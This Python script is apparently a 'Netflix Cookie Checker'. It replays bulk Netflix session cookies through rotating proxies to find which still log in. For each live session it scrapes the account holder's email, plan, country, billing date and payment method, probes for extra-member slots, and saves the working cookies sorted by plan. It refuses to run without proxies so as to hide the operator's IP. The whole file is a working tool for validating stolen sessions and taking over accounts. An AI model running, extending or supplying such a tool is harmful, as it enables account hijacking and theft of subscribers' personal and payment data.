import json
import hashlib
import os
import re
import sys
import time
import requests
import tkinter as tk
from tkinter import filedialog
from urllib.parse import urlparse
from requests.exceptions import RequestException, ConnectionError
from http.client import RemoteDisconnected
from bs4 import BeautifulSoup
from colorama import init, Fore, Style
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
from cookie_parser import (
    load_cookie_targets,
    get_plan_folder,
    extract_account_info,
    format_cookie_filename,
)

# ─────────────────────────────────────────────────────────────────────────────
# Init
# ─────────────────────────────────────────────────────────────────────────────
init()

BANNER = f"""{Fore.RED}
  _   _      _    __ _ _
 | \\ | | ___| |_ / _| (_)_  __
 |  \\| |/ _ \\ __| |_| | \\ \\/ /
 | |\\  |  __/ |_|  _| | |>  <
 |_| \\_|\\___|\\__|_| |_|_/_/\\_\\
{Fore.YELLOW}      Cookie Checker — https://github.com/matheeshapathirana/Netflix-cookie-checker
{Style.RESET_ALL}"""

print(BANNER)
print(Fore.YELLOW + "Initializing, please wait...\n" + Fore.RESET)

# ─────────────────────────────────────────────────────────────────────────────
# Global state
# ─────────────────────────────────────────────────────────────────────────────
working_cookies_path = "working_cookies"
exceptions = 0
working_cookies = 0
expired_cookies = 0
duplicate_cookies = 0
extra_memberships = 0
start = time.time()

plan = None
email = None
info = None
extra_members = None
country = None
next_bill = None
payment = None

lock = Lock()
num_threads = 10  # Define the maximum number of threads here

# ───────────────────────────────────────────────────────
# | Network Speed  | Recommended threads                |
# |----------------|-------------------------------------|
# | < 5 Mbps       | 1-3                                |
# | 5-20 Mbps      | 3-5                                |
# | 20-100 Mbps    | 5-10                               |
# | > 100 Mbps     | 10-20                              |
# ───────────────────────────────────────────────────────

max_retries = 3  # Define the maximum number of retries

# Proxy globals (populated during setup)
valid_proxies: list = []  # list of {"http": url, "https": url}
proxy_index = 0
USE_PROXY = False
seen_cookie_fingerprints: set[str] = set()


# ─────────────────────────────────────────────────────────────────────────────
# Extraction helpers
# ─────────────────────────────────────────────────────────────────────────────

def load_cookies_from_json(path: str) -> list:
    with open(path, "r", encoding="utf-8") as f:
        return json.load(f)


def cookie_fingerprint(cookies: list) -> str:
    """
    Build a stable fingerprint from actual cookie entries only.
    Metadata rows appended by this checker do not include name/value, so they
    are ignored and will not change duplicate detection.
    """
    parts = []
    for cookie in cookies:
        if not isinstance(cookie, dict) or "name" not in cookie or "value" not in cookie:
            continue
        domain = str(cookie.get("domain", "")).lower()
        path = str(cookie.get("path", ""))
        name = str(cookie.get("name", ""))
        value = str(cookie.get("value", ""))
        parts.append(f"{domain}\t{path}\t{name}\t{value}")
    if not parts:
        return ""
    payload = "\n".join(sorted(parts))
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()


def load_cookie_fingerprints(folder: str) -> set[str]:
    fingerprints = set()
    if not os.path.isdir(folder):
        return fingerprints

    for root, _, files in os.walk(folder):
        for filename in files:
            if not filename.lower().endswith(".json"):
                continue
            path = os.path.join(root, filename)
            try:
                fingerprint = cookie_fingerprint(load_cookies_from_json(path))
                if fingerprint:
                    fingerprints.add(fingerprint)
            except Exception:
                pass
    return fingerprints


def proxy_label(proxies: dict | None) -> str:
    if not proxies:
        return "n/a"
    return proxies.get("https") or proxies.get("http") or "n/a"


def is_netflix_account_url(url: str) -> bool:
    """Netflix redirects valid /YourAccount sessions to /account."""
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path == "/account"


def is_netflix_login_url(url: str) -> bool:
    """Expired cookies are redirected to a localized /login URL."""
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path.endswith("/login")


def is_netflix_browse_url(url: str) -> bool:
    """Working subscribed cookies should be able to reach /browse."""
    parsed = urlparse(url)
    host = parsed.netloc.lower()
    path = parsed.path.rstrip("/").lower()
    return host.endswith("netflix.com") and path.startswith("/browse")


# ─────────────────────────────────────────────────────────────────────────────
# Proxy utilities
# ─────────────────────────────────────────────────────────────────────────────

def get_next_proxy() -> dict | None:
    """Return next proxy via round-robin (thread-safe)."""
    global proxy_index
    if not valid_proxies:
        return None
    with lock:
        p = valid_proxies[proxy_index % len(valid_proxies)]
        proxy_index += 1
    return p


def ask_yes_no(prompt: str) -> bool:
    while True:
        ans = input(prompt + " [y/n]: ").strip().lower()
        if ans in ("y", "yes"):
            return True
        if ans in ("n", "no"):
            return False
        print(Fore.RED + "  Please enter y or n." + Fore.RESET)


def pick_proxy_file() -> str | None:
    root = tk.Tk()
    root.withdraw()
    root.attributes("-topmost", True)
    path = filedialog.askopenfilename(
        title="Select proxy file",
        filetypes=[("Text files", "*.txt"), ("All files", "*.*")],
    )
    root.destroy()
    return path or None


def pick_proxy_type() -> str:
    options = {"1": "http", "2": "https", "3": "socks4", "4": "socks5"}
    print(Fore.CYAN + "\nSelect proxy type:" + Fore.RESET)
    for k, v in options.items():
        print(f"  [{k}] {v.upper()}")
    while True:
        choice = input("  Enter number (1-4): ").strip()
        if choice in options:
            return options[choice]
        print(Fore.RED + "  Invalid choice, try again." + Fore.RESET)


def parse_proxy_line(line: str, proxy_type: str) -> str | None:
    """
    Parse a proxy line in any of these formats:
      host:port
      host:port:user:pass
      user:pass@host:port
    Returns a full proxy URL or None if un-parseable.
    """
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "@" in line:
        return f"{proxy_type}://{line}"
    parts = line.split(":")
    if len(parts) == 2:
        return f"{proxy_type}://{parts[0]}:{parts[1]}"
    if len(parts) == 4:
        host, port, user, passwd = parts
        return f"{proxy_type}://{user}:{passwd}@{host}:{port}"
    return None


def validate_proxy(proxy_url: str, timeout: int = 8) -> bool:
    proxies = {"http": proxy_url, "https": proxy_url}
    try:
        with requests.Session() as session:
            session.trust_env = False
            r = session.get("https://www.google.com", proxies=proxies, timeout=timeout)
        return r.status_code < 500
    except Exception:
        return False


def load_and_validate_proxies(filepath: str, proxy_type: str) -> list:
    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
        raw_lines = f.readlines()

    proxy_urls = [u for u in (parse_proxy_line(l, proxy_type) for l in raw_lines) if u]

    if not proxy_urls:
        print(Fore.RED + "[⚠️]  No parseable proxies found in the file." + Fore.RESET)
        return []

    print(
        Fore.YELLOW
        + f"\n[🔍] Validating {len(proxy_urls)} proxies, please wait..."
        + Fore.RESET
    )

    good = []
    bad_count = 0
    c_lock = Lock()

    def _check(url: str):
        nonlocal bad_count
        ok = validate_proxy(url)
        with c_lock:
            if ok:
                good.append({"http": url, "https": url})
                print(Fore.GREEN + f"  [✔] LIVE  — {url}" + Fore.RESET)
            else:
                bad_count += 1
                print(Fore.RED + f"  [✘] DEAD  — {url}" + Fore.RESET)

    with ThreadPoolExecutor(max_workers=min(20, len(proxy_urls))) as ex:
        for _ in as_completed([ex.submit(_check, u) for u in proxy_urls]):
            pass

    print(
        Fore.YELLOW + f"\n[📊] Proxy validation done — "
        + Fore.GREEN + f"{len(good)} live"
        + Fore.YELLOW + " / "
        + Fore.RED + f"{bad_count} dead"
        + Fore.RESET + "\n"
    )
    return good


# ─────────────────────────────────────────────────────────────────────────────
# Proxy setup entry-point
# ─────────────────────────────────────────────────────────────────────────────

def setup_proxies():
    global valid_proxies, USE_PROXY

    if not ask_yes_no(Fore.CYAN + "Do you want to use proxies?" + Fore.RESET):
        print(Fore.YELLOW + "[ℹ️]  Running without proxies.\n" + Fore.RESET)
        return

    print(Fore.CYAN + "\n[📂] A file picker will open — select your proxy list..." + Fore.RESET)
    proxy_file = pick_proxy_file()
    if not proxy_file:
        print(Fore.RED + "[⚠️]  No file selected. Proxy mode cancelled; stopping to protect your real IP.\n" + Fore.RESET)
        sys.exit(1)

    print(Fore.GREEN + f"[✔]  Proxy file : {proxy_file}" + Fore.RESET)

    proxy_type = pick_proxy_type()
    print(Fore.GREEN + f"[✔]  Proxy type : {proxy_type.upper()}\n" + Fore.RESET)

    validated = load_and_validate_proxies(proxy_file, proxy_type)
    if not validated:
        print(Fore.RED + "[⚠️]  No live proxies found. Stopping to protect your real IP.\n" + Fore.RESET)
        sys.exit(1)

    valid_proxies = validated
    USE_PROXY = True
    print(Fore.GREEN + f"[✔]  {len(valid_proxies)} live proxies loaded. Proxy mode ON.\n" + Fore.RESET)


# ─────────────────────────────────────────────────────────────────────────────
# Core cookie checker
# ─────────────────────────────────────────────────────────────────────────────

def open_webpage_with_cookies(session, link: str, json_cookies: list, filename: str) -> bool:
    global working_cookies, expired_cookies, plan, email, duplicate_cookies
    global info, extra_memberships, extra_members, country, next_bill, payment

    session.cookies.clear()
    session.trust_env = False
    for cookie in json_cookies:
        session.cookies.set(cookie["name"], cookie["value"])

    session.headers.update({"Accept-Encoding": "identity"})

    # Assign a proxy for this session
    if USE_PROXY:
        proxy = get_next_proxy()
        if proxy:
            session.proxies.update(proxy)

    attempt = 0
    while attempt < max_retries:
        try:
            request_proxies = dict(session.proxies) if USE_PROXY else None
            response = session.get(link, timeout=20, allow_redirects=True, proxies=request_proxies)
            response.raise_for_status()
            if not is_netflix_account_url(response.url):
                with lock:
                    reason = "redirected to login" if is_netflix_login_url(response.url) else f"ended at {response.url}"
                    proxy_tag = f" | Proxy: {proxy_label(request_proxies)}" if USE_PROXY else ""
                    print(Fore.RED + f"[❌] Cookie not working — {filename} ({reason}){proxy_tag}" + Fore.RESET)
                    expired_cookies += 1
                return False

            browse_resp = session.get(
                "https://www.netflix.com/browse",
                timeout=20,
                allow_redirects=True,
                proxies=request_proxies,
            )
            browse_resp.raise_for_status()
            if not is_netflix_browse_url(browse_resp.url):
                with lock:
                    reason = f"browse redirected to {browse_resp.url}"
                    proxy_tag = f" | Proxy: {proxy_label(request_proxies)}" if USE_PROXY else ""
                    print(Fore.RED + f"[❌] Cookie not working — {filename} ({reason}){proxy_tag}" + Fore.RESET)
                    expired_cookies += 1
                return False

            content = response.text
            soup = BeautifulSoup(content, "lxml")
            info = extract_account_info(content, soup)

            plan = info["plan"]
            email = info["email"]
            country = info["country"]
            next_bill = info["next_bill"]
            payment = info["payment"]

            # Extra-membership probe
            em_resp = session.get(
                "https://www.netflix.com/accountowner/addextramember",
                allow_redirects=False,
                timeout=20,
                proxies=request_proxies,
            )
            if em_resp.status_code == 200:
                extra_memberships += 1
                extra_members = True
            else:
                extra_members = False

            os.makedirs(working_cookies_path, exist_ok=True)
            return True

        except (RequestException, ConnectionError, RemoteDisconnected) as e:
            with lock:
                print(
                    Fore.RED
                    + f"[⚠️] Request error: {e!s} — {filename} "
                    + f"(attempt {attempt + 1}/{max_retries})"
                    + (f" | Proxy: {proxy_label(session.proxies)}" if USE_PROXY else "")
                    + Fore.RESET
                )
            attempt += 1
            # Rotate proxy on retry
            if USE_PROXY:
                proxy = get_next_proxy()
                if proxy:
                    session.proxies.update(proxy)
            time.sleep(1)

    with lock:
        print(Fore.RED + f"[❌] Failed after {max_retries} attempts — {filename}" + Fore.RESET)
    return False


total_target_count = 0


def process_cookie_target(target: tuple):
    global duplicate_cookies, working_cookies, exceptions, extra_memberships

    filename, cookies = target
    url = "https://www.netflix.com/YourAccount"
    try:
        fingerprint = cookie_fingerprint(cookies)
        with requests.Session() as session:
            if open_webpage_with_cookies(session, url, cookies, filename):
                out_name = format_cookie_filename(country, email, plan, next_bill, payment, extra_members)

                plan_folder = get_plan_folder(plan)
                plan_dir = os.path.join(working_cookies_path, plan_folder)
                os.makedirs(plan_dir, exist_ok=True)
                out_path = os.path.join(plan_dir, out_name)

                with lock:
                    if (fingerprint and fingerprint in seen_cookie_fingerprints) or os.path.isfile(out_path):
                        print(
                            Fore.YELLOW
                            + f"[!] Duplicate — {filename} | Plan: {plan} | Email: {email}"
                            + Fore.RESET
                        )
                        duplicate_cookies += 1
                    else:
                        with open(out_path, "w", encoding="utf-8") as jf:
                            json.dump(cookies, jf, indent=4)
                        if fingerprint:
                            seen_cookie_fingerprints.add(fingerprint)
                        working_cookies += 1

                        # Ghi thong tin chi tiet tai khoan vao accounts.txt
                        log_entry = (
                            f"Email: {email}\n"
                            f"Country: {country}\n"
                            f"Plan: {plan}\n"
                            f"Next Bill: {next_bill}\n"
                            f"Payment: {payment}\n"
                            f"Extra Member: {extra_members}\n"
                            f"File: {out_name}\n"
                            f"------------------------------------------------------------\n"
                        )
                        for log_target in (os.path.join(working_cookies_path, "accounts.txt"), os.path.join(plan_dir, "accounts.txt")):
                            try:
                                with open(log_target, "a", encoding="utf-8") as af:
                                    af.write(log_entry)
                            except Exception:
                                pass

                        proxy_tag = (
                            f" | Proxy: {session.proxies.get('http', 'n/a')}"
                            if USE_PROXY else ""
                        )
                        print(
                            Fore.GREEN
                            + f"[+] Working — [{country}] [{plan_folder}] {filename} | "
                            + f"Plan: {plan} | Email: {email} | Next Bill: {next_bill} | Payment: {payment} | "
                            + f"Extra: {extra_members}{proxy_tag}"
                            + Fore.RESET
                        )

    except Exception as e:
        with lock:
            print(Fore.RED + f"[!] Error: {e!s} — {filename}" + Fore.RESET)
            exceptions += 1


# ─────────────────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────────────────

def main():
    global seen_cookie_fingerprints, total_target_count

    # 1. Proxy setup (ask, file-pick, validate) before any checking starts
    setup_proxies()

    # 2. Xac dinh nguon cookies (ho tro json_cookies, cookies hoac file txt/json don le)
    cookie_source = "json_cookies"
    targets = []
    if os.path.exists(cookie_source):
        targets = load_cookie_targets(cookie_source)

    if not targets and os.path.exists("cookies"):
        cookie_source = "cookies"
        targets = load_cookie_targets(cookie_source)

    if not targets:
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        selected = filedialog.askdirectory(title="Select cookies folder")
        if not selected:
            selected = filedialog.askopenfilename(
                title="Select cookie file",
                filetypes=[("Cookie files", "*.txt *.json"), ("All files", "*.*")]
            )
        root.destroy()
        if selected:
            cookie_source = selected
            targets = load_cookie_targets(cookie_source)

    if not targets:
        print(
            Fore.RED
            + "[!] No valid cookies found. Please check your cookie files."
            + Fore.RESET
        )
        sys.exit(1)

    total_target_count = len(targets)
    seen_cookie_fingerprints = load_cookie_fingerprints(working_cookies_path)

    if os.path.isdir(working_cookies_path):
        print(
            Fore.YELLOW
            + "[*] 'working_cookies' already exists — new results will be appended.\n"
            + Fore.RESET
        )

    proxy_info = (
        f"ON ({len(valid_proxies)} live)" if USE_PROXY else "OFF"
    )
    print(
        Fore.CYAN
        + f"[*] Starting — {len(targets)} cookie(s) from '{cookie_source}' | "
        + f"threads: {num_threads} | proxy: {proxy_info}\n"
        + Fore.RESET
    )

    # 3. Run checker
    with ThreadPoolExecutor(max_workers=num_threads) as executor:
        executor.map(process_cookie_target, targets)


try:
    main()
    end = time.time()
    elapsed = round(end - start)

    total = total_target_count
    proxy_summary = (
        f"Yes ({len(valid_proxies)} live)" if USE_PROXY else "No"
    )

    print(
        Fore.YELLOW
        + "\n==================================="
        + f"\n  Summary"
        + f"\n  Total cookies      : {total}"
        + f"\n  Working cookies    : {working_cookies}"
        + f"\n  Extra memberships  : {extra_memberships}"
        + f"\n  Expired cookies    : {expired_cookies}"
        + f"\n  Duplicate cookies  : {duplicate_cookies}"
        + f"\n  Errors / invalid   : {exceptions}"
        + f"\n  Proxies used       : {proxy_summary}"
        + f"\n  Time elapsed       : {elapsed}s"
        + "\n==================================="
        + Fore.RESET
    )
except KeyboardInterrupt:
    print(Fore.RED + "\n[⚠️] Interrupted by user." + Fore.RESET)
    sys.exit(0)
